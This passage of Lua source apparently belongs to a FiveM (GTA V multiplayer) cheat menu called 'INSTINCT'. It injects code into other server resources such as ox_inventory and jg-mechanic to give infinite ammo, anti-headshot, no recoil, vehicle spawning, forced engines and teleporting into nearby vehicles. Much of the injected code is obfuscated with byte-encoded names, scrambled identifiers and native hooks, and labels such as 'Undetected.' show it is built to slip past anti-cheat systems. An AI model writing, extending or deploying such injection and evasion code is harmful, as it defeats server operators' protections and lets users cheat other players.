                                        local components = {0xED265A1C, 0xD67B4F2D, 0x249A17D5, 0xD9D3AC92, 0x7B0033B3, 0x64F9C62B, 0xCE8C0772, 0x5ED6C128, 0x33BA12E8, 0x81786CA9, 0x10E6BA2B, 0x350966FB, 0xBB46E417, 0x937ED0B7, 0xB9835B2E, 0xB92C6979, 0x334A5203, 0x82158B86, 0xB16A3CD}
                                        for _, comp in ipairs(components) do 
                                            if HasPedGotWeaponComponent(ped, currentWep, comp) then
                                                RemoveWeaponComponentFromPed(ped, currentWep, comp) 
                                            end
                                        end
                                    ]])
                                elseif value == "Flashlight" then
                                    MachoInjectResourceRaw("ox_inventory", [[
                                        local ped = PlayerPedId()
                                        local currentWep = GetSelectedPedWeapon(ped)
                                        local flashlights = {0x7BC4CD10, 0x43FD5F0E, 0xC7AE6C97, 0xA196D98C}
                                        for _, comp in ipairs(flashlights) do 
                                            if HasPedGotWeaponComponent(ped, currentWep, comp) then
                                                RemoveWeaponComponentFromPed(ped, currentWep, comp) 
                                            end
                                        end
                                    ]])
                                elseif value == "Scopes" then
                                    MachoInjectResourceRaw("ox_inventory", [[
                                        local ped = PlayerPedId()
                                        local currentWep = GetSelectedPedWeapon(ped)
                                        local scopes = {0xC2CC3929, 0x9D2FBA71, 0xA27457FC, 0x5F333923, 0xC16479C7, 0x3CC6BD52, 0x1621AD14, 0x435976C4}
                                        for _, comp in ipairs(scopes) do 
                                            if HasPedGotWeaponComponent(ped, currentWep, comp) then
                                                RemoveWeaponComponentFromPed(ped, currentWep, comp) 
                                            end
                                        end
                                    ]])
                                elseif value == "Grip" then
                                    MachoInjectResourceRaw("ox_inventory", [[
                                        local ped = PlayerPedId()
                                        local currentWep = GetSelectedPedWeapon(ped)
                                        local grips = {0xC7086851, 0xE5264706}
                                        for _, comp in ipairs(grips) do 
                                            if HasPedGotWeaponComponent(ped, currentWep, comp) then
                                                RemoveWeaponComponentFromPed(ped, currentWep, comp) 
                                            end
                                        end
                                    ]])
                                end
                            end
                        },
                        {
                            type = "slider",
                            label = "Refill Ammo",
                            desc = "Ammo refill into the current weapon.",
                            scrollType = "onEnter",
                            value = 1,
                            min = 1,
                            max = 300,
                            step = 1.0,
                            onSelect = function(value)
                                MachoInjectResourceRaw("ox_inventory", [[
                                    local ped = PlayerPedId()
                                    local found, currentWep = GetCurrentPedWeapon(ped, true)
                                    
                                    if found and currentWep ~= GetHashKey("WEAPON_UNARMED") then
                                        SetPedAmmo(ped, currentWep, ]] .. math.floor(value) .. [[)
                                    end
                                ]])
                            end
                        },
                        { type = "checkbox", label = "Infinite Ammo", desc = "Infinite Ammo, this might be detected on certain servers", checked = false,
                            onSelect = function(checked)
                                if checked then
                                    self:EnableInfiniteAmmo(checked)
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Anti-Headshot",
                            checked = false,
                            desc = "This will prevent you from being headshot.",
                            onSelect = function(checked)
                                if checked then
                                    self:Notify("success", "INSTINCT", "Enabled Anti-Headshot", 5000)
                                    MachoInjectResourceRaw('any', [[
                                        local bp = setmetatable({}, {
                                            __index = function(_, k)
                                                local v = _G[k]
                                                return type(v) == "function" and function(...) return v(...) end or v
                                            end
                                        })

                                        _G.AntiHeadshot = true
                                        CreateThread(function()
                                            local lastHealth = bp.GetEntityHealth(bp.PlayerPedId())
                                            while _G.AntiHeadshot do
                                                local ped = bp.PlayerPedId()
                                                bp.SetPedSuffersCriticalHits(ped, false)

                                                local health = bp.GetEntityHealth(ped)
                                                local _, bone = bp.GetPedLastDamageBone(ped)

                                                if bone == 31086 and health < lastHealth then
                                                    bp.SetEntityHealth(ped, lastHealth)
                                                    bp.ClearPedLastDamageBone(ped)
                                                else
                                                    lastHealth = health
                                                end

                                                Wait(0)
                                            end
                                        end)
                                    ]])
                                else
                                    MachoInjectResourceRaw('any', [[
                                        _G.AntiHeadshot = false
                                        SetPedSuffersCriticalHits(PlayerPedId(), true)
                                    ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Ignore Max Range",
                            desc = "Allows you to ignore max range.",
                            checked = false,
                            onSelect = function(checked)
                                if checked then
                                    MachoInjectResourceRaw(targetRes, [[
                                        _G.IgnoreMaxActive = true
                                        Citizen.CreateThread(function()
                                            while _G.IgnoreMaxActive do
                                                Wait(0)
                                                SetPedResetFlag(PlayerPedId(), 95, GetMaxRangeOfCurrentPedWeapon(PlayerPedId()) < 250.0)
                                            end
                                        end)
                                    ]])
                                else
                                    MachoInjectResourceRaw(targetRes, [[
                                        _G.IgnoreMaxActive = false
                                    ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "No Recoil",
                            desc = "Undetected.",
                            checked = false,
                            onSelect = function(checked)
                                if checked then
                                    MachoInjectResourceRaw(targetRes, [[
                                        _G.NoRecoilActive = true
                                        Citizen.CreateThread(function()
                                            while _G.NoRecoilActive do
                                                Wait(0)
                                                local cam = GetRenderingCam()
                                                StopGameplayCamShaking(true)
                                                StopCamShaking(cam, true)
                                                ShakeGameplayCam = function(shakeName, intensity)
                                                    return 1
                                                end
                                            end
                                        end)
                                    ]])
                                else
                                    MachoInjectResourceRaw(targetRes, [[
                                        _G.NoRecoilActive = false
                                    ]])
                                end
                            end
                        },
                    }
                },
            }
        },
        {
            icon = "ph ph-car",
            label = "Vehicle Options",
            type = "subMenu",
            categories = {
                {
                    label = "Spawner",
                    tabs = {
                        { type = "divider", label = "All Vehicles" },
                        { type = "button", label = "Addon",
                            onSelect = function()
                                KeyboardInput("Addon Vehicle", "", function(val)
                                    if val and val ~= "" then
                                        self:SpawnSelectedVehicle(val)
                                    end
                                end, "typeable")
                            end
                        },
                        {
                            icon = "ph ph-car",
                            label = "Sedans",
                            type = "scrollable",
                            scrollType = "onEnter",
                            value = 1,
                            values = { "asea", "asea2", "asterope", "asterope2", "cinquemila", "driftchavosv6", "cog55", "cog552", "cognoscenti", "cognoscenti2", "deity", "hardy", "drifthardy", "emperor", "emperor2", "emperor3", "fugitive", "glendale", "glendale2", "impaler5", "ingot", "intruder", "minimus", "limo2", "premier", "primo", "primo2", "regina", "rhinehart", "romero", "schafter2", "schafter5", "schafter6", "stafford", "stanier", "stratum", "stretch", "superd", "surge", "tailgater", "tailgater2", "warrener", "warrener2", "washington" },
                            onSelect = function(selected)
                                self:SpawnSelectedVehicle(selected)
                            end
                        },
                        {
                            icon = "ph ph-car",
                            label = "SUVs",
                            type = "scrollable",
                            scrollType = "onEnter",
                            value = 1,
                            values = { "aleutian", "astron", "baller", "baller2", "baller3", "baller4", "baller5", "baller6", "baller7", "baller8", "bjxl", "cavalcade", "cavalcade2", "cavalcade3", "contender", "dorado", "dubsta", "dubsta2", "everon3", "fq2", "granger", "granger2", "gresley", "habanero", "huntley", "issi8", "iwagen", "jubilee", "landstalker", "landstalker2", "mesa", "mesa2", "novak", "patriot", "patriot2", "radi", "rebla", "rocoto", "seminole", "seminole2", "serrano", "squaddie", "toros", "vivanite", "woodlander", "xls", "xls2" },
                            onSelect = function(selected)
                                self:SpawnSelectedVehicle(selected)
                            end
                        },
                        {
                            icon = "ph ph-car",
                            label = "Coupes",
                            type = "scrollable",
                            scrollType = "onEnter",
                            value = 1,
                            values = { "cogcabrio", "driftfr36", "exemplar", "f620", "felon", "felon2", "fr36", "jackal", "kanjosj", "oracle", "oracle2", "postlude", "previon", "sentinel", "sentinel2", "windsor", "windsor2", "zion", "zion2" },
                            onSelect = function(selected)
                                self:SpawnSelectedVehicle(selected)
                            end
                        },
                        {
                            icon = "ph ph-car",
                            label = "Muscles",
                            type = "scrollable",
                            scrollType = "onEnter",
                            value = 1,
                            values = { "blade", "brigham", "broadway", "buccaneer", "buccaneer2", "buffalo4", "buffalo5", "chino", "chino2", "clique", "clique2", "coquette3", "deviant", "dominator", "dominator2", "dominator3", "dominator4", "dominator5", "dominator6", "dominator7", "dominator8", "dominator9", "driftdominator10", "driftyosemite", "dukes", "dukes2", "dukes3", "ellie", "eudora", "faction", "faction2", "faction3", "gauntlet", "gauntlet2", "gauntlet3", "gauntlet4", "gauntlet5", "driftgauntlet4", "greenwood", "hermes", "hotknife", "hustler", "impaler", "impaler2", "impaler3", "impaler4", "impaler6", "imperator", "imperator2", "imperator3", "lurcher", "manana2", "moonbeam", "moonbeam2", "nightshade", "peyote2", "phoenix", "picador", "ratloader", "ratloader2", "ruiner", "ruiner2", "ruiner3", "ruiner4", "sabregt", "sabregt2", "slamvan", "slamvan2", "slamvan3", "slamvan4", "slamvan5", "slamvan6", "stalion", "stalion2", "tahoma", "tampa", "tampa3", "tampa4", "tulip", "tulip2", "vamos", "vigero", "vigero2", "vigero3", "virgo", "virgo2", "virgo3", "voodoo", "voodoo2", "weevil2", "yosemite", "yosemite2" },
                            onSelect = function(selected)
                                self:SpawnSelectedVehicle(selected)
                            end
                        },
                        {
                            icon = "ph ph-car",
                            label = "Sports Classic",
                            type = "scrollable",
                            scrollType = "onEnter",
                            value = 1,
                            values = { "ardent", "btype", "btype2", "btype3", "casco", "cheburek", "cheetah2", "cheetah3", "coquette2", "deluxo", "dynasty", "fagaloa", "feltzer3", "gt500", "infernus2", "jb700", "jb7002", "mamba", "manana", "michelli", "monroe", "nebula", "peyote", "peyote3", "pigalle", "rapidgt3", "retinue", "retinue2", "savestra", "stinger", "stingergt", "stromberg", "swinger", "toreador", "torero", "tornado", "tornado2", "tornado3", "tornado4", "tornado5", "tornado6", "turismo2", "viseris", "z190", "zion3", "ztype" },
                            onSelect = function(selected)
                                self:SpawnSelectedVehicle(selected)
                            end
                        },
                        {
                            icon = "ph ph-car",
                            label = "Sports",
                            type = "scrollable",
                            value = 1,
                            values = { "alpha", "banshee", "bestiagts", "blista2", "blista3", "buffalo", "buffalo2", "buffalo3", "calico", "carbonizzare", "comet2", "comet3", "comet4", "comet5", "comet6", "comet7", "coquette", "coquette4", "corsita", "coureur", "cypher", "drafter", "drifteuros", "driftfuto", "driftjester", "driftremus", "drifttampa", "driftzr350", "elegy", "elegy2", "euros", "everon2", "feltzer2", "flashgt", "furoregt", "fusilade", "futo", "futo2", "gauntlet6", "gb200", "growler", "hotring", "imorgon", "issi7", "italigto", "italirsx", "jester", "jester2", "jester3", "jester4", "jugular", "khamelion", "komoda", "kuruma", "kuruma2", "locust", "lynx", "massacro", "massacro2", "neo", "neon", "ninef", "ninef2", "omnis", "omnisegt", "panthere", "paragon", "paragon2", "pariah", "penumbra", "penumbra2", "r300", "raiden", "rapidgt", "rapidgt2", "rapidgt4", "raptor", "remus", "revolter", "rt3000", "ruston", "schafter3", "schafter4", "schlagen", "schwarzer", "sentinel3", "sentinel4", "sentinel5", "seven70", "sm722", "specter", "specter2", "stingertt", "streiter", "sugoi", "sultan", "sultan2", "sultan3", "surano", "tampa2", "tenf", "tenf2", "tropos", "vectre", "verlierer2", "veto", "veto2", "vstr", "zr350", "zr380", "zr3802", "zr3803" },
                            onSelect = function(selected)
                                self:SpawnSelectedVehicle(selected)
                            end
                        },
                        {
                            icon = "ph ph-car",
                            label = "Super",
                            type = "scrollable",
                            scrollType = "onEnter",
                            value = 1,
                            values = { "adder", "autarch", "banshee2", "bullet", "champion", "cheetah", "cyclone", "deveste", "emerus", "entity2", "entity3", "entityxf", "fmj", "furia", "gp1", "ignus", "infernus", "italigtb", "italigtb2", "krieger", "le7b", "lm87", "nero", "nero2", "osiris", "penetrator", "pfister811", "prototipo", "reaper", "s80", "sc1", "scramjet", "sheava", "sultanrs", "suzume", "t20", "taipan", "tempesta", "tezeract", "thrax", "tigon", "torero2", "turismo3", "turismor", "tyrant", "tyrus", "vacca", "vagner", "vigilante", "virtue", "visione", "voltic", "voltic2", "xa21", "zeno", "zentorno", "zorrusso" },
                            onSelect = function(selected)
                                self:SpawnSelectedVehicle(selected)
                            end
                        },
                        {
                            icon = "ph ph-car",
                            label = "Motorcycles",
                            type = "scrollable",
                            scrollType = "onEnter",
                            value = 1,
                            values = { "akuma", "avarus", "bagger", "bati", "bati2", "bf400", "carbonrs", "chimera", "cliffhanger", "daemon", "daemon2", "deathbike", "deathbike2", "deathbike3", "defiler", "diablous", "diablous2", "double", "enduro", "esskey", "faggio", "faggio2", "faggio3", "fcr", "fcr2", "gargoyle", "hakuchou", "hakuchou2", "hexer", "innovation", "lectro", "manchez", "manchez2", "manchez3", "nemesis", "nightblade", "oppressor", "oppressor2", "pcj", "powersurge", "ratbike", "reever", "rrocket", "ruffian", "sanchez", "sanchez2", "sanctus", "shinobi", "shotaro", "sovereign", "stryder", "thrust", "vader", "vindicator", "vortex", "wolfsbane", "zombiea", "zombieb" },
                            onSelect = function(selected)
                                self:SpawnSelectedVehicle(selected)
                            end
                        },
                        {
                            icon = "ph ph-car",
                            label = "Off-Road",
                            type = "scrollable",
                            scrollType = "onEnter",
                            value = 1,
                            values = { "bfinjection", "bifta", "blazer", "blazer2", "blazer3", "blazer4", "blazer5", "bodhi2", "boor", "brawler", "bruiser", "bruiser2", "bruiser3", "brutus", "brutus2", "brutus3", "caracara", "caracara2", "dloader", "draugur", "driftl352", "dubsta3", "dune", "dune2", "dune3", "dune4", "dune5", "freecrawler", "hellion", "insurgent", "insurgent2", "insurgent3", "kalahari", "kamacho", "l35", "l352", "marshall", "menacer", "mesa3", "monster", "monster3", "monster4", "monster5", "monstrociti", "nightshark", "outlaw", "patriot3", "rancherxl", "rancherxl2", "ratel", "rcbandito", "rebel", "rebel2", "riata", "sandking", "sandking2", "technical", "technical2", "technical3", "terminus", "trophytruck", "trophytruck2", "vagrant", "verus", "winky", "yosemite3", "zhaba" },
                            onSelect = function(selected)
                                self:SpawnSelectedVehicle(selected)
                            end
                        },
                        {
                            icon = "ph ph-car",
                            label = "Industrial",
                            type = "scrollable",
                            scrollType = "onEnter",
                            value = 1,
                            values = { "bulldozer", "cutter", "dump", "flatbed", "flatbed2", "guardian", "handler", "mixer", "mixer2", "rubble", "tiptruck", "tiptruck2" },
                            onSelect = function(selected)
                                self:SpawnSelectedVehicle(selected)
                            end
                        },
                        {
                            icon = "ph ph-car",
                            label = "Utility",
                            type = "scrollable",
                            scrollType = "onEnter",
                            value = 1,
                            values = { "airtug", "armytanker", "armytrailer", "armytrailer2", "baletrailer", "boattrailer", "boattrailer2", "boattrailer3", "caddy", "caddy2", "caddy3", "docktrailer", "docktug", "forklift", "freighttrailer", "graintrailer", "mower", "proptrailer", "raketrailer", "ripley", "sadler", "sadler2", "scrap", "slamtruck", "tanker", "tanker2", "towtruck", "towtruck2", "towtruck3", "towtruck4", "tr2", "tr3", "tr4", "tractor", "tractor2", "tractor3", "trailerlarge", "trailerlogs", "trailers", "trailers2", "trailers3", "trailers4", "trailers5", "trailersmall", "trflat", "tvtrailer", "tvtrailer2", "utillitruck", "utillitruck2", "utillitruck3" },
                            onSelect = function(selected)
                                self:SpawnSelectedVehicle(selected)
                            end
                        },
                        {
                            icon = "ph ph-car",
                            label = "Vans",
                            type = "scrollable",
                            scrollType = "onEnter",
                            value = 1,
                            values = { "bison", "bison2", "bison3", "bobcatxl", "boxville", "boxville2", "boxville3", "boxville4", "boxville5", "boxville6", "burrito", "burrito2", "burrito3", "burrito4", "burrito5", "camper", "gburrito", "gburrito2", "journey", "journey2", "minivan", "minivan2", "paradise", "pony", "pony2", "rumpo", "rumpo2", "rumpo3", "speedo", "speedo2", "speedo4", "speedo5", "surfer", "surfer2", "surfer3", "taco", "youga", "youga2", "youga3", "youga4" },
                            onSelect = function(selected)
                                self:SpawnSelectedVehicle(selected)
                            end
                        },
                    }
                },
                {
                    label = "Customization",
                    tabs = {
                        { type = "subMenu", label = "Tuning",
                            subTabs = {
                                { type = "button", label = "Max All Tuning", desc = "Apply maximum performance and visual mods to your vehicle",
                                    onSelect = function()
                                        if GetResourceState("jg-mechanic") == "started" then
                                            executeCode('jg-mechanic', [[
                                                local ped = PlayerPedId()
                                                local veh = GetVehiclePedIsUsing(ped)
                                                if veh and veh ~= 0 then
                                                    SafeRunNative(SetVehicleModKit, veh, 0)
                                                    SafeRunNative(SetVehicleWheelType, veh, 7)
                                                    
                                                    for i = 0, 16 do
                                                        local max = GetNumVehicleMods(veh, i)
                                                        if max and max > 0 then SafeRunNative(SetVehicleMod, veh, i, max - 1, false) end
                                                    end
                                                    for i = 17, 22 do ToggleVehicleMod(veh, i, true) end

                                                    SafeRunNative(SetVehicleMod, veh, 23, 1, false)
                                                    SafeRunNative(SetVehicleMod, veh, 24, 1, false)
                                                    for _, mod in ipairs({ 25, 27, 28, 30, 33, 34, 35 }) do
                                                        local max = GetNumVehicleMods(veh, mod)
                                                        if max and max > 0 then SafeRunNative(SetVehicleMod, veh, mod, max - 1, false) end
                                                    end
                                                    local max38 = GetNumVehicleMods(veh, 38)
                                                    if max38 and max38 > 0 then SafeRunNative(SetVehicleMod, veh, 38, max38 - 1, true) end
                                                    SafeRunNative(SetVehicleWindowTint, veh, 1)
                                                    SafeRunNative(SetVehicleTyresCanBurst, veh, false)
                                                    local currentProps = exports['jg-mechanic']:getVehicleProperties(veh)
                                                    exports['jg-mechanic']:setVehicleProperties(veh, currentProps)
                                                end
                                            ]])
                                        else
                                            executeCode('any', [[
                                                local ped = PlayerPedId()
                                                local veh = GetVehiclePedIsUsing(ped)
                                                if veh and veh ~= 0 then
                                                    SafeRunNative(SetVehicleModKit, veh, 0)
                                                    SafeRunNative(SetVehicleWheelType, veh, 7)
                                                    for i = 0, 16 do
                                                        local max = GetNumVehicleMods(veh, i)
                                                        if max and max > 0 then SafeRunNative(SetVehicleMod, veh, i, max - 1, false) end
                                                    end
                                                    for i = 17, 22 do ToggleVehicleMod(veh, i, true) end
                                                    SafeRunNative(SetVehicleMod, veh, 23, 1, false)
                                                    SafeRunNative(SetVehicleMod, veh, 24, 1, false)
                                                    for _, mod in ipairs({ 25, 27, 28, 30, 33, 34, 35 }) do
                                                        local max = GetNumVehicleMods(veh, mod)
                                                        if max and max > 0 then SafeRunNative(SetVehicleMod, veh, mod, max - 1, false) end
                                                    end
                                                    local max38 = GetNumVehicleMods(veh, 38)
                                                    if max38 and max38 > 0 then SafeRunNative(SetVehicleMod, veh, 38, max38 - 1, true) end
                                                    SafeRunNative(SetVehicleWindowTint, veh, 1)
                                                    SafeRunNative(SetVehicleTyresCanBurst, veh, false)
                                                end
                                            ]])
                                        end
                                    end
                                },
                            }
                        },
                        { type = "divider", label = "Vehicle Options" },
                        {
                            type = "button",
                            label = "Set License Plate",
                            onSelect = function()
                                KeyboardInput("Set License Plate", "", function(val)
                                    if val and val ~= "" then
                                        local injectedCode = string.format([[
                                            local ped = PlayerPedId()
                                            local veh = GetVehiclePedIsUsing(ped)
                                            if veh and veh ~= 0 then
                                                local originalPlate = GetVehicleNumberPlateText(veh)
                                                local hookedVeh = veh
                                                MachoHookNative(0x7CE1CCB9B293020E, function(vehicle)
                                                    if vehicle == hookedVeh then
                                                        return false, originalPlate
                                                    end
                                                    return true, GetVehicleNumberPlateText(vehicle)
                                                end)
                                                SetVehicleNumberPlateText(veh, "%s")
                                            end
                                        ]], val)

                                        executeCode("any", injectedCode)
                                    else
                                        INSTINCT:Notify("Invalid input", "Please enter a valid license plate.", "error")
                                    end
                                end, "typeable")
                            end
                        },
                        { type = "button", label = "Repair Vehicle",
                            onSelect = function()
                                if GetResourceState("jg-mechanic") == "started" then
                                    MachoInjectResource2(NewThreadNs, "jg-mechanic", [[
                                        local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                                        if not vehicle then
                                            return
                                        end
                                        Framework.Client.RepairVehicle(vehicle)
                                    ]])
                                else
                                    MachoInjectResource2(NewThreadNs, 'any', [[
                                        local function _b(str)
                                            local t = {}
                                            for i = 1, #str do t[i] = string.byte(str, i) end
                                            return t
                                        end

                                        local function _d(tbl)
                                            local s = ""
                                            for i = 1, #tbl do s = s .. string.char(tbl[i]) end
                                            return s
                                        end

                                        local function _g(n)
                                            local k = _d(n)
                                            local f = _G[k]
                                            return f
                                        end

                                        local function _w(n)
                                            return Citizen.Wait(n)
                                        end

                                        local ped = _g(_b("PlayerPedId"))()
                                        local vehicle = _g(_b("GetVehiclePedIsIn"))(ped, false)
                                        
                                        if vehicle and vehicle ~= 0 and _g(_b("DoesEntityExist"))(vehicle) then
                                            _g(_b("SetVehicleFixed"))(vehicle)
                                            _g(_b("SetVehicleDeformationFixed"))(vehicle)
                                            _g(_b("SetVehicleUndriveable"))(vehicle, false)
                                            _g(_b("SetVehicleEngineOn"))(vehicle, true, true, true)
                                            _g(_b("SetVehicleEngineHealth"))(vehicle, 1000.0)
                                            _g(_b("SetVehicleBodyHealth"))(vehicle, 1000.0)
                                            _g(_b("SetVehiclePetrolTankHealth"))(vehicle, 1000.0)
                                            _g(_b("SetVehicleFuelLevel"))(vehicle, 100.0)
                                        end
                                    ]])
                                end
                            end
                        },
                        { type = "button", label = "Clean Vehicle",
                            onSelect = function()
                                executeCode('any', [[
                                    local veh = GetVehiclePedIsUsing(PlayerPedId())
                                    if veh and veh ~= 0 then
                                        SetVehicleDirtLevel(veh, 0.0)
                                    end
                                ]])
                            end
                        },
                        { type = "button", label = "Force Vehicle Engine",
                            onSelect = function()
                            Injection(GetResourceState("monitor") == "started" and "monitor" or GetResourceState("ox_lib") == "started" and "ox_lib" or "any", [[
                                function hNative(nativeName, newFunction)
                                    local originalNative = _G[nativeName]
                                    if not originalNative or type(originalNative) ~= "function" then
                                        return
                                    end

                                    _G[nativeName] = function(...)
                                        return newFunction(originalNative, ...)
                                    end
                                end

                                hNative("CreateThread", function(originalFn, ...) return originalFn(...) end)
                                hNative("Wait", function(originalFn, ...) return originalFn(...) end)
                                hNative("GetVehiclePedIsTryingToEnter", function(originalFn, ...) return originalFn(...) end)
                                hNative("GetVehiclePedIsIn", function(originalFn, ...) return originalFn(...) end)
                                hNative("SetVehicleEngineOn", function(originalFn, ...) return originalFn(...) end)
                                hNative("SetVehicleUndriveable", function(originalFn, ...) return originalFn(...) end)
                                hNative("IsPedInVehicle", function(originalFn, ...) return originalFn(...) end)
                                hNative("IsPedInVehicle", function(originalFn, ...) return false end)
                                hNative("SetVehicleEngineCanDegrade", function(originalFn, ...) return false end)
                                hNative("SetVehicleKeepEngineOnWhenAbandoned", function(originalFn, ...) return originalFn(...) end)
                                hNative("GetVehicleEngineHealth", function(originalFn, ...) return originalFn(...) end)
                                hNative("SetVehicleEngineHealth", function(originalFn, ...) return originalFn(...) end)
                                hNative("SetVehicleEngineCanDegrade", function(originalFn, ...) return originalFn(...) end)
                                hNative("PlayerPedId", function(originalFn, ...) return originalFn(...) end)

                                if GhYtReFdCxWaQzLp == nil then GhYtReFdCxWaQzLp = false end
                                GhYtReFdCxWaQzLp = true

                                local function OpAsDfGhJkLzXcVb()
                                    local lMnbVcXzZaSdFg = CreateThread
                                    lMnbVcXzZaSdFg(function()
                                        local QwErTyUiOp         = _G.PlayerPedId
                                        local AsDfGhJkLz         = _G.GetVehiclePedIsIn
                                        local TyUiOpAsDfGh       = _G.GetVehiclePedIsTryingToEnter
                                        local ZxCvBnMqWeRtYu     = _G.SetVehicleEngineOn
                                        local ErTyUiOpAsDfGh     = _G.SetVehicleUndriveable
                                        local KeEpOnAb           = _G.SetVehicleKeepEngineOnWhenAbandoned
                                        local En_g_Health_Get    = _G.GetVehicleEngineHealth
                                        local En_g_Health_Set    = _G.SetVehicleEngineHealth
                                        local En_g_Degrade_Set   = _G.SetVehicleEngineCanDegrade
                                        local No_Hotwire_Set     = _G.SetVehicleNeedsToBeHotwired

                                        local function _tick(vh)
                                            if vh and vh ~= 0 then
                                                No_Hotwire_Set(vh, false)
                                                En_g_Degrade_Set(vh, false)
                                                ErTyUiOpAsDfGh(vh, false)
                                                KeEpOnAb(vh, true)

                                                local eh = En_g_Health_Get(vh)
                                                if (not eh) or eh < 300.0 then
                                                    En_g_Health_Set(vh, 900.0)
                                                end

                                                ZxCvBnMqWeRtYu(vh, true, true, true)
                                            end
                                        end

                                        while GhYtReFdCxWaQzLp and not Unloaded do
                                            local p  = QwErTyUiOp()

                                            _tick(AsDfGhJkLz(p, false))
                                            _tick(TyUiOpAsDfGh(p))
                                            _tick(AsDfGhJkLz(p, true))

                                            Wait(0)
                                        end
                                    end)
                                end

                                OpAsDfGhJkLzXcVb()
                            ]])
                        end, function()
                            Injection(GetResourceState("monitor") == "started" and "monitor" or GetResourceState("ox_lib") == "started" and "ox_lib" or "any", [[

                                function hNative(nativeName, newFunction)
                                    local originalNative = _G[nativeName]
                                    if not originalNative or type(originalNative) ~= "function" then
                                        return
                                    end

                                    _G[nativeName] = function(...)
                                        return newFunction(originalNative, ...)
                                    end
                                end

                                hNative("CreateThread", function(originalFn, ...) return originalFn(...) end)
                                hNative("Wait", function(originalFn, ...) return originalFn(...) end)
                                hNative("GetVehiclePedIsTryingToEnter", function(originalFn, ...) return originalFn(...) end)
                                hNative("GetVehiclePedIsIn", function(originalFn, ...) return originalFn(...) end)
                                hNative("SetVehicleEngineOn", function(originalFn, ...) return originalFn(...) end)
                                hNative("SetVehicleUndriveable", function(originalFn, ...) return originalFn(...) end)
                                hNative("SetVehicleKeepEngineOnWhenAbandoned", function(originalFn, ...) return originalFn(...) end)
                                hNative("GetVehicleEngineHealth", function(originalFn, ...) return originalFn(...) end)
                                hNative("SetVehicleEngineHealth", function(originalFn, ...) return originalFn(...) end)
                                hNative("SetVehicleEngineCanDegrade", function(originalFn, ...) return originalFn(...) end)
                                hNative("PlayerPedId", function(originalFn, ...) return originalFn(...) end)

                                GhYtReFdCxWaQzLp = false
                                local v = GetVehiclePedIsIn(PlayerPedId(), false)
                                if v and v ~= 0 then
                                    SetVehicleKeepEngineOnWhenAbandoned(v, false)
                                    SetVehicleEngineCanDegrade(v, true)
                                    SetVehicleUndriveable(v, false)
                                end
                            ]])
                            end
                        },
                        { type = "button", label = "Delete Vehicle",
                            onSelect = function()
                                executeCode('any', [[
                                    local veh = GetVehiclePedIsUsing(PlayerPedId())
                                    if veh and veh ~= 0 then
                                        DeleteVehicle(veh)
                                    end
                                ]])
                            end
                        },
                        { type = "button", label = "Lock Closest Vehicle",
                            onSelect = function()
                                executeCode('any', [[
                                    local ped = PlayerPedId()
                                    local pos = GetEntityCoords(ped)
                                    local veh = GetClosestVehicle(pos.x, pos.y, pos.z, 5.0, 0, 70)
                                    if veh and DoesEntityExist(veh) then
                                        for i = 1, 2 do
                                            SetVehicleDoorsLockedForAllPlayers(veh, true)
                                            Wait(1)
                                        end
                                    end
                                ]])
                            end
                        },
                        { type = "button", label = "Unlock Closest Vehicle",
                            onSelect = function()
                                executeCode('any', [[
                                    local ped = PlayerPedId()
                                    local pos = GetEntityCoords(ped)
                                    local veh = GetClosestVehicle(pos.x, pos.y, pos.z, 5.0, 0, 70)
                                    if veh and DoesEntityExist(veh) then
                                        for i = 1, 2 do
                                            SetVehicleDoorsLockedForAllPlayers(veh, false)
                                            Wait(1)
                                        end
                                    end
                                ]])
                            end
                        },
                        { type = "button", label = "Teleport into Closest Vehicle",
                            onSelect = function()
                                INSTINCT:Notify("success", "INSTINCT", "Teleported into Vehicle", 3000)
                                MachoInjectResourceRaw(GetResourceState("monitor") == "started" and "monitor" or GetResourceState("ox_lib") == "started" and "ox_lib" or "any", [[
                                    function hNative(nativeName, newFunction)
                                        local originalNative = _G[nativeName]
                                        if not originalNative or type(originalNative) ~= "function" then
                                            return
                                        end

                                        _G[nativeName] = function(...)
                                            return newFunction(originalNative, ...)
                                        end
                                    end

                                    hNative("CreateThread", function(originalFn, ...) return originalFn(...) end)
                                    hNative("Wait", function(originalFn, ...) return originalFn(...) end)
                                    hNative("SetPedIntoVehicle", function(originalFn, ...) return originalFn(...) end)
                                    hNative("GetClosestVehicle", function(originalFn, ...) return originalFn(...) end)
                                    hNative("SetVehicleForwardSpeed", function(originalFn, ...) return originalFn(...) end)
                                    hNative("GetEntityCoords", function(originalFn, ...) return originalFn(...) end)
                                    hNative("IsPedInAnyVehicle", function(originalFn, ...) return originalFn(...) end)
                                    hNative("DoesEntityExist", function(originalFn, ...) return originalFn(...) end)
                                    hNative("GetPedInVehicleSeat", function(originalFn, ...) return originalFn(...) end)
                                    hNative("PlayerPedId", function(originalFn, ...) return originalFn(...) end)

                                    local function uPKcoBaEHmnK()
                                        local ziCFzHyzxaLX = SetPedIntoVehicle
                                        local YPPvDlOGBghA = GetClosestVehicle

                                        local Coords = GetEntityCoords(PlayerPedId())
                                        local vehicle = YPPvDlOGBghA(Coords.x, Coords.y, Coords.z, 15.0, 0, 70)

                                        if DoesEntityExist(vehicle) and not IsPedInAnyVehicle(PlayerPedId(), false) then
                                            if GetPedInVehicleSeat(vehicle, -1) == 0 then
                                                ziCFzHyzxaLX(PlayerPedId(), vehicle, -1)
                                            else
                                                ziCFzHyzxaLX(PlayerPedId(), vehicle, 0)
                                            end
                                        end
                                    end

                                    uPKcoBaEHmnK()
                                ]])
                            end
                        },
                        { type = "button", label = "Remove All Doors",
                            onSelect = function()
                                MachoInjectResourceRaw("any", [[
                                    local playerPed = PlayerPedId()
                                    local vehicle = GetVehiclePedIsIn(playerPed, false)

                                    if vehicle == 0 then return end
                                    for i = 0, 3 do
                                        SetVehicleDoorBroken(vehicle, i, false)
                                    end

                                    SetVehicleDoorOpen(vehicle, 5, false, false)
                                ]])
                            end
                        },
                        { type = "divider", label = "Toggles" },
                        {
                            type = "checkbox",
                            label = "Vehicle Fly",
                            checked = false,
                            onSelect = function(checked)
                                if checked then
                                    INSTINCT:Notify("success", "INSTINCT", "Press [Y] Select a vehicle to control. | [G] Fly the vehicle. | [L] Freeze/unfreeze the vehicle", 3000)
                                    Control_Vehicle = true
                                    Control_Vehicle_Thread = CreateThread(function()
                                        while Control_Vehicle do
                                            Wait(0)
